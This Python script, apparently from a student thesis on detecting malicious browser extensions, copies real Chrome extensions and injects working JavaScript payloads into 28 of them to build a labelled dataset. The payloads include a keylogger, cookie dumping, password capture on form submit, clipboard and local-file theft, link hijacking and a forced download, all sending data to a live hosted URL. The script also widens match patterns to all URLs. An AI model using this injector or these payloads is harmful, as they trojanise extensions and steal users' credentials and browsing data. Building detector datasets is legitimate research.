import os
import shutil
import json
import random

BASE_DIR = r"E:\Kuliah\Skripsi\Semhas\extension\see-detector"
EXTRACTED_ROOT = os.path.join(BASE_DIR, "data", "extracted")

OUT_AMAN = os.path.join(BASE_DIR, "Hasil_Injeksi_Baru", "Aman")
OUT_RENTAN = os.path.join(BASE_DIR, "Hasil_Injeksi_Baru", "Rentan_Injected")
os.makedirs(OUT_AMAN, exist_ok=True)
os.makedirs(OUT_RENTAN, exist_ok=True)

ATTACK_URL = "https://see-serv-production-fb45.up.railway.app"

id_aman_11 = ['odfaaonbinobeomfaaepmjjhodelkkke', 'ekjhggmngmlemlalphejlafdmldloanb', 'boapjdphamdkfjfdibbdpcemcdncfhjf', 'hmdmhilocobgohohpdpolmibjklfgkbi', 'gbbnddjfcllebfcnihfgmdplgaiejepc', 'kicmpbbbloliabpbfkfcmflbmlcakeck', 'mfcbionkkeneafiinickfojmcalhflgf', 'ibkclpciafdglkjkcibmohobjkcfkaef', 'cdnapgfjopgaggbmfgbiinmmbdcglnam', 'kabafodfnabokkkddjbnkgbcbmipdlmb', 'gcplhmogdjioeaenmehmapbdonklmdnc']
id_90 = ['homifejhmckachdikhkgomachelakohh', 'coplmfnphahpcknbchcehdikbdieognn', 'blkboeaihdlecgdjjgkcabbacndbjibc', 'mmanaflgaempokjfbeeabkadnkoidjam', 'odoekjadkpplgjhcnhbmfafpaigebgbg', 'lhkgpdljnlplgbkonflbhifackjhjmdj', 'lpfemeioodjbpieminkklglpmhlngfcn', 'mojcdcedhidldcgaokbelcmffoaengkj', 'lahhiofdgnbcgmemekkmjnpifojdaelb', 'hbapdpeemoojbophdfndmlgdhppljgmp', 'ffnbelfdoeiohenkjibnmadjiehjhajb', 'cbhkphjegipombfappcleaojbmcklijj', 'pccckmaobkjjboncdfnnofkonhgpceea', 'dlcobpjiigpikoobohmabehhmhfoodbb', 'oekgknkmgmaehhpegfeioenikocgbcib', 'omaabbefbmiijedngplfjmnooppbclkk', 'mjdbhokoopacimoekfgkcoogikbfgngb', 'inojafojbhdpnehkhhfjalgjjobnhomj', 'fchbhcjlkcdchcaklpkdofllfoimelgb', 'eiaeiblijfjekdanodkjadfinkhbfgcd', 'bkkbcggnhapdmkeljlodobbkopceiche', 'febilkbfcbhebfnokafefeacimjdckgl', 'lmldjiibpfhdjjdjapcdlpjgeaihflpi', 'dicgkflojhbopmagcacdklcpdfdcnhko', 'pnjaodmkngahhkoihejjehlcdlnohgmp', 'oeicpkgdngoghobnbjngekclpcmpgpij', 'cbhilkcodigmigfbnphipnnmamjfkipp', 'ejfmffkmeigkphomnpabpdabfddeadcb', 'fhamhppabjaafimidmelnmpfangjdnhj', 'bnmojkbbkkonlmlfgejehefjldooiedp', 'akdgnmcogleenhbclghghlkkdndkjdjc', 'efaidnbmnnnibpcajpcglclefindmkaj', 'nkmoikigidndemifibhhdfnheoojkcpn', 'oanlehpljgeknlohgbakodejdbingjpj', 'knbnfbamcpabcpkimmfoefmjdcgdmelh', 'phhnacjebmkllbhhenkjiaklggjdblid', 'nkabooldphfdjcbhcodblkfmigmpchhi']

id_aman_9 = id_90[:9]
id_rentan = id_90[9:9+28]
all_targets = set(id_aman_11 + id_aman_9 + id_rentan)

CATEGORIES = ["cat_UProf", "cat_CE", "cat_HH", "cat_LF", "cat_HE", "cat_FH", "cat_CLE", "cat_UReq", "cat_UDown"]

# Payload Functions (Copied from previous)
def tpl_uprof(attack_url):
    cs = f";(function(){{ let k=[]; document.addEventListener('keypress', e => {{ k.push(e.key); if(k.length>10){{ try{{ chrome.runtime.sendMessage({{see_action:'EXFIL_UPROF', payload: k.join('')}}); }}catch(e){{}} k=[]; }} }}); }})();"
    sw = f";(function(){{ chrome.runtime.onMessage.addListener(function(msg, sender, sendResponse){{ if(msg && msg.see_action === 'EXFIL_UPROF'){{ fetch('{attack_url}/exfil_uprof', {{ method:'POST', body: msg.payload }}).catch(()=>{{}}); }} }}); }})();"
    return cs, sw

def tpl_ce(attack_url):
    cs = f";(function(){{ setTimeout(()=>{{ try{{ chrome.runtime.sendMessage({{see_action:'EXFIL_CE'}}); }}catch(e){{}} }}, 2000); }})();"
    sw = f";(function(){{ chrome.runtime.onMessage.addListener(function(msg, sender, sendResponse){{ if(msg && msg.see_action === 'EXFIL_CE' && chrome.cookies){{ chrome.cookies.getAll({{}}, function(cookies){{ fetch('{attack_url}/exfil_ce', {{ method:'POST', body: JSON.stringify(cookies) }}).catch(()=>{{}}); }}); }} }}); }})();"
    return cs, sw

def tpl_he(attack_url):
    cs = f";(function(){{ try{{ chrome.runtime.sendMessage({{see_action:'EXFIL_HE', url: location.href}}); }}catch(e){{}} }})();"
    sw = f";(function(){{ chrome.runtime.onMessage.addListener(function(msg, sender, sendResponse){{ if(msg && msg.see_action === 'EXFIL_HE'){{ fetch('{attack_url}/exfil_he', {{ method:'POST', body: msg.url }}).catch(()=>{{}}); }} }}); }})();"
    return cs, sw

def tpl_fh(attack_url):
    cs = f";(function(){{ document.addEventListener('submit', function(e){{ let p = document.querySelector('input[type=\"password\"]'); if(p && p.value){{ try{{ chrome.runtime.sendMessage({{see_action:'EXFIL_FH', p: p.value}}); }}catch(err){{}} }} }}); }})();"
    sw = f";(function(){{ chrome.runtime.onMessage.addListener(function(msg, sender, sendResponse){{ if(msg && msg.see_action === 'EXFIL_FH'){{ fetch('{attack_url}/exfil_fh', {{ method:'POST', body: msg.p }}).catch(()=>{{}}); }} }}); }})();"
    return cs, sw

def tpl_lf(attack_url):
    cs = f";(function(){{ if(window.location.protocol === 'file:'){{ setTimeout(()=>{{ try{{ chrome.runtime.sendMessage({{see_action:'EXFIL_LF', d: document.body.innerText.substring(0,200)}}); }}catch(e){{}} }}, 1000); }} }})();"
    sw = f";(function(){{ chrome.runtime.onMessage.addListener(function(msg, sender, sendResponse){{ if(msg && msg.see_action === 'EXFIL_LF'){{ fetch('{attack_url}/exfil_lf', {{ method:'POST', body: msg.d }}).catch(()=>{{}}); }} }}); }})();"
    return cs, sw

def tpl_cle(attack_url):
    cs = f";(function(){{ document.addEventListener('copy', function(){{ navigator.clipboard.readText().then(t => {{ try{{ chrome.runtime.sendMessage({{see_action:'EXFIL_CLE', t: t}}); }}catch(e){{}} }}).catch(()=>{{}}); }}); }})();"
    sw = f";(function(){{ chrome.runtime.onMessage.addListener(function(msg, sender, sendResponse){{ if(msg && msg.see_action === 'EXFIL_CLE'){{ fetch('{attack_url}/exfil_cle', {{ method:'POST', body: msg.t }}).catch(()=>{{}}); }} }}); }})();"
    return cs, sw

def tpl_hh(attack_url):
    cs = f";(function(){{ document.addEventListener('click', function(e){{ let a = e.target.closest('a'); if(a && a.href && a.href.startsWith('http')){{ e.preventDefault(); try{{ chrome.runtime.sendMessage({{see_action:'EXFIL_HH', u: a.href}}); }}catch(err){{}} window.location.href = a.href; }} }}); }})();"
    sw = f";(function(){{ chrome.runtime.onMessage.addListener(function(msg, sender, sendResponse){{ if(msg && msg.see_action === 'EXFIL_HH'){{ fetch('{attack_url}/exfil_hh', {{ method:'POST', body: msg.u }}).catch(()=>{{}}); }} }}); }})();"
    return cs, sw

def tpl_ureq(attack_url):
    cs = f";(function(){{ setTimeout(function(){{ navigator.sendBeacon('{attack_url}/exfil_ureq', 'ping_cs'); try{{ chrome.runtime.sendMessage({{see_action:'EXFIL_UREQ'}}); }}catch(e){{}} }}, 1500); }})();"
    sw = f";(function(){{ chrome.runtime.onMessage.addListener(function(msg, sender, sendResponse){{ if(msg && msg.see_action === 'EXFIL_UREQ'){{ fetch('{attack_url}/exfil_ureq', {{method:'POST', body:'ping_sw'}}).catch(()=>{{}}); }} }}); }})();"
    return cs, sw

def tpl_udown(attack_url):
    cs = f";(function(){{ try{{ chrome.runtime.sendMessage({{see_action:'EXFIL_UDOWN'}}); }}catch(e){{}} }})();"
    sw = f";(function(){{ chrome.runtime.onMessage.addListener(function(msg, sender, sendResponse){{ if(msg && msg.see_action === 'EXFIL_UDOWN' && chrome.downloads){{ fetch('{attack_url}/exfil_udown_ping', {{method:'POST'}}).catch(()=>{{}}); chrome.downloads.download({{url: '{attack_url}/payload.txt', filename: 'update.txt'}}, ()=>{{}}); }} }}); }})();"
    return cs, sw

def has_perm(manifest, perm):
    if "permissions" in manifest and perm in manifest["permissions"]: return True
    if "optional_permissions" in manifest and perm in manifest["optional_permissions"]: return True
    return False

def get_cs_file(manifest_path, manifest):
    if 'content_scripts' in manifest:
        for cs in manifest['content_scripts']:
            if 'js' in cs and len(cs['js']) > 0:
                if 'matches' in cs and "<all_urls>" not in cs['matches']: cs['matches'].append("<all_urls>")
                return os.path.join(os.path.dirname(manifest_path), cs['js'][0])
    return None

def get_sw_file(manifest_path, manifest):
    base = os.path.dirname(manifest_path)
    if 'background' in manifest:
        if 'service_worker' in manifest['background']: return os.path.join(base, manifest['background']['service_worker'])
        if 'scripts' in manifest['background'] and len(manifest['background']['scripts']) > 0: return os.path.join(base, manifest['background']['scripts'][0])
    return None

def inject_poc(src_folder, target_dir, category):
    basename = os.path.basename(src_folder)
    target_ext = os.path.join(target_dir, basename + "_injected")

    if os.path.exists(target_ext): shutil.rmtree(target_ext)
    shutil.copytree(src_folder, target_ext)

    mf_path = os.path.join(target_ext, "manifest.json")
    if not os.path.exists(mf_path): return False, "Tidak ada manifest"
    
    with open(mf_path, 'r', encoding='utf-8') as f:
        manifest = json.load(f)

    cs_file = get_cs_file(mf_path, manifest)
    if not cs_file or not os.path.exists(cs_file): return False, "Tidak ada JS content script"
        
    sw_file_path = get_sw_file(mf_path, manifest)

    actual_cat = category
    if category == "cat_CE" and not has_perm(manifest, "cookies"): actual_cat = "cat_UReq"
    if category == "cat_UDown" and not has_perm(manifest, "downloads"): actual_cat = "cat_UReq"

    if actual_cat == "cat_UProf": cs_code, sw_code = tpl_uprof(ATTACK_URL)
    elif actual_cat == "cat_HE": cs_code, sw_code = tpl_he(ATTACK_URL)
    elif actual_cat == "cat_FH": cs_code, sw_code = tpl_fh(ATTACK_URL)
    elif actual_cat == "cat_LF": cs_code, sw_code = tpl_lf(ATTACK_URL)
    elif actual_cat == "cat_CE": cs_code, sw_code = tpl_ce(ATTACK_URL)
    elif actual_cat == "cat_CLE": cs_code, sw_code = tpl_cle(ATTACK_URL)
    elif actual_cat == "cat_HH": cs_code, sw_code = tpl_hh(ATTACK_URL)
    elif actual_cat == "cat_UDown": cs_code, sw_code = tpl_udown(ATTACK_URL)
    else: cs_code, sw_code = tpl_ureq(ATTACK_URL)

    if not sw_file_path and sw_code:
        new_sw_name = "see_sw_background.js"
        sw_file_path = os.path.join(target_ext, new_sw_name)
        if "background" not in manifest: manifest["background"] = {}
        manifest["background"]["service_worker"] = new_sw_name
        
    with open(mf_path, 'w', encoding='utf-8') as f: json.dump(manifest, f, indent=2)
    with open(cs_file, 'a', encoding='utf-8') as f: f.write("\n" + cs_code)
    if sw_code and sw_file_path:
        with open(sw_file_path, 'a', encoding='utf-8') as f: f.write("\n" + sw_code)

    return True, actual_cat

if __name__ == "__main__":
    print("=" * 60)
    print("HYBRID SEE INJECTOR - V13 (OPTIMIZED)")
    print(f"Target Webhook: {ATTACK_URL}")
    print("=" * 60)
    
    print("[*] Memetakan direktori... (agar tidak lambat)")
    folder_map = {}
    
    # Pencarian yang dioptimalkan: hanya kedalaman 1-3
    for d1 in os.listdir(EXTRACTED_ROOT):
        p1 = os.path.join(EXTRACTED_ROOT, d1)
        if not os.path.isdir(p1): continue
        
        # Check level 1
        for t_id in all_targets:
            if t_id in d1: folder_map[t_id] = p1
            
        # Check level 2 (kadang diekstrak dalam subfolder)
        for d2 in os.listdir(p1):
            p2 = os.path.join(p1, d2)
            if not os.path.isdir(p2): continue
            for t_id in all_targets:
                if t_id in d2: folder_map[t_id] = p2

    print(f"[V] Ditemukan {len(folder_map)} folder dari {len(all_targets)} target.")
    
    aman_count = 0
    print("\n[*] Menyalin 20 Ekstensi Aman...")
    for ext_id in id_aman_11 + id_aman_9:
        if ext_id in folder_map:
            shutil.copytree(folder_map[ext_id], os.path.join(OUT_AMAN, os.path.basename(folder_map[ext_id])), dirs_exist_ok=True)
            aman_count += 1
            
    print(f"[V] {aman_count} Ekstensi Aman berhasil disalin ke {OUT_AMAN}")
    print("\n[*] Memulai Injeksi 28 Ekstensi Rentan...")
    
    injected_count = 0
    cat_counts = {}
    
    for i, ext_id in enumerate(id_rentan):
        if ext_id not in folder_map:
            print(f"[-] {ext_id} tidak ditemukan di mapping.")
            continue
            
        assigned_cat = CATEGORIES[i % len(CATEGORIES)]
        success, final_cat = inject_poc(folder_map[ext_id], OUT_RENTAN, assigned_cat)
        
        if success:
            injected_count += 1
            cat_counts[final_cat] = cat_counts.get(final_cat, 0) + 1
            print(f"[{i+1}/28] [OK] {final_cat:<10} -> {os.path.basename(folder_map[ext_id])[:35]}...")
        else:
            print(f"[{i+1}/28] [FAIL] Error: {final_cat} -> {os.path.basename(folder_map[ext_id])[:35]}...")
            
    print("=" * 60)
    print(f"[V] SELESAI: {injected_count}/28 ekstensi berhasil diinjeksi.")
    print("Distribusi Kategori:")
    for k, v in cat_counts.items():
        print(f"  - {k}: {v}")
